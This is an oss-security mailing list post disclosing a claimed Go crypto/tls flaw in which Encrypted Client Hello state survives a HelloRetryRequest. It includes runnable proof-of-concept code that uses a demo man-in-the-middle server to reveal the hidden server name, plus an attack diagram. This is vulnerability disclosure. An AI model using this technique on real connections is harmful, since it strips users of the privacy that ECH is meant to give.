X-Archive-Source: openwall-scrape
X-Archive-Source-URL: https://www.openwall.com/lists/oss-security/2026/12/19/3
Message-ID: <CALj3r0jqixZ+407OGM-SHdeDJceQssbSmhp_Q40TdL1BwkMb=Q@mail.gmail.com>
Date: Sat, 19 Dec 2026 10:10:34 +0800
From: Coia Prant <coiaprant@...il.com>
To: oss-security@...ts.openwall.com
Subject: Re: [Golang] crypto/tls: ECH HRR acceptance state not rolled back on final ServerHello rejection (RFC 9849 §6.1.5 MUST terminate)
Content-Type: text/plain; charset=utf-8

Coia Prant <coiaprant@...il.com> 于2026年12月19日周六 05:44写道：
> PoC: https://go.dev/play/p/TrSNG78keg4 (Don't DDoS Internet Protocol
> Police's Demo Server, This is a criminal act, Thanks.)
>
> Running it produces:
>
> ```text
> ECHConfig Proof: ServerName: research.cloudflare.com, ECHAccepted: true
> MITM Attack: ServerName: research.cloudflare.com, ECHAccepted: true
> Error: tls: failed to verify certificate: x509: certificate is valid
> for *.gov.cooking, gov.cooking, not research.cloudflare.com
> ```

Update:
PoC: https://go.dev/play/p/e_1-ZV1kfWl
Note: Add ECHConfig fetch since Cloudflare static key rotation too quick

Also attach as plaintext:
```go
package main

import (
"crypto/tls"
"encoding/base64"
"fmt"
"net"
)

func main() {
// dig HTTPS research.cloudflare.com
echConfigList, err :=
base64.StdEncoding.DecodeString("AEX+DQBBCwAgACBh1awccRkJuT9DnZScYBL4OTEEVKnMK6e6Vb7ajmyHVAAEAAEAAQASY2xvdWRmbGFyZS1lY2guY29tAAA=")
if err != nil {
panic(err)
}

tlsConfig := &tls.Config{
CurvePreferences:               []tls.CurveID{tls.MLKEM1024,
tls.CurveP521}, // expected HRR P521
ServerName:                     "research.cloudflare.com",
EncryptedClientHelloConfigList: echConfigList,
}

retry:
// fetch/validate ECHConfig from Cloudflare
proof, err := tls.Dial("tcp", "research.cloudflare.com:443", tlsConfig)
switch err := err.(type) {
case nil:
// static key not rotated, ECHConfig proof is valid
proof.Close()
case *tls.ECHRejectionError:
// Cloudflare key rotation too quick, retry with new ECHConfigList
tlsConfig.EncryptedClientHelloConfigList = err.RetryConfigList
goto retry
default:
panic(err)
}
connState := proof.ConnectionState()
fmt.Printf("ECHConfig Proof: ServerName: %s, ECHAccepted: %t\n",
connState.ServerName, connState.ECHAccepted)

// Demo MITM Server
conn, err := net.Dial("tcp", "138.2.110.117:443")
if err != nil {
panic(err)
}

tlsConn := tls.Client(conn, tlsConfig)
err = tlsConn.Handshake()
if err == nil {
panic("Handshake should fail because we are under MITM attack, but it
succeeded")
}

fmt.Printf("MITM Attack: ServerName: %s, ECHAccepted: %t\n",
tlsConn.ConnectionState().ServerName,
tlsConn.ConnectionState().ECHAccepted)
// expected: tls: failed to verify certificate: x509: certificate is
valid for rickroll.de, not cloudflare-ech.com
// got: tls: failed to verify certificate: x509: certificate is valid
for rickroll.de, not research.cloudflare.com
fmt.Printf("Error: %s\n", err)

// I think nobody think I owns Cloudflare's private key, so this is a
vulnerability in TLS 1.3 ECH HRR
// It allows MITM to bypass ECH and get the real server name.
//
// Overview of the attack:
//
//   Client                   Attacker (MITM)          Real backend (Cloudflare)
//   ------                   ---------------          -------------------------
//
//   [CH+ECH]   --relay-->    --relay-->
//                            <--relay--               <--[HRR + ECH ACCEPT]
//   [CH2]      ----------->  (hijacked) (connection closed)
//                            <--[SH][EE][Cert]
//
//   cert != inner SNI  ->  [Alert]     ->  Guess FAILED
//   cert == inner SNI  ->  [Blocking]  ->  Guess SUCCEEDED  (attacker
withholds CertVerify)
//
//   use tls.Dial + tlsConn.ConnectionState().PeerCertificates to get
candidate certs to try.
//
// All your privacy is belong to us.
// - Your best friend, the Man-in-the-Middle.

// Neal Patel <nealpatel@...gle.com>
// To: Internet Protocol Police (RFC 8962)
//
// Hi,
//
// We do not consider this to be a vulnerability;
// feel free to open a public issue

// See RFC 9849, Section 10.12.1: Client Reaction Attack Mitigation
//
// See RFC 9849, Section 6.1.5:
// 6.1.5.  Handshaking with ClientHelloInner

//    If the server accepts ECH, the client proceeds with the connection as
//    in [RFC8446], with the following modifications:

//    The client behaves as if it had sent ClientHelloInner as the
//    ClientHello.  That is, it evaluates the handshake using the
//    ClientHelloInner's preferences, and, when computing the transcript
//    hash (Section 4.4.1 of [RFC8446]), it uses ClientHelloInner as the
//    first ClientHello.

//    If the server responds with a HelloRetryRequest, the client computes
//    the updated ClientHello message as follows:

//    1.  It computes a second ClientHelloInner based on the first
//        ClientHelloInner, as in Section 4.1.4 of [RFC8446].  The
//        ClientHelloInner's "encrypted_client_hello" extension is left
//        unmodified.

//    2.  It constructs EncodedClientHelloInner as described in
//        Section 5.1.

//    3.  It constructs a second partial ClientHelloOuterAAD message.  This
//        message MUST be syntactically valid.  The extensions MAY be
//        copied from the original ClientHelloOuter unmodified or omitted.
//        If not sensitive, the client MAY copy updated extensions from the
//        second ClientHelloInner for compression.

//    4.  It encrypts EncodedClientHelloInner as described in
//        Section 6.1.1, using the second partial ClientHelloOuterAAD, to
//        obtain a second ClientHelloOuter.  It reuses the original HPKE
//        encryption context computed in Section 6.1 and uses the empty
//        string for enc.

//        The HPKE context maintains a sequence number, so this operation
//        internally uses a fresh nonce for each AEAD operation.  Reusing
//        the HPKE context avoids an attack described in Section 10.12.2.

//    The client then sends the second ClientHelloOuter to the server.
//    However, as above, it uses the second ClientHelloInner for
//    preferences, and both the ClientHelloInner messages for the
//    transcript hash.  Additionally, it checks the resulting ServerHello
//    for ECH acceptance as in Section 6.1.4.  If the ServerHello does not
//    also indicate ECH acceptance, the client MUST terminate the
//    connection with an "illegal_parameter" alert.
}
```
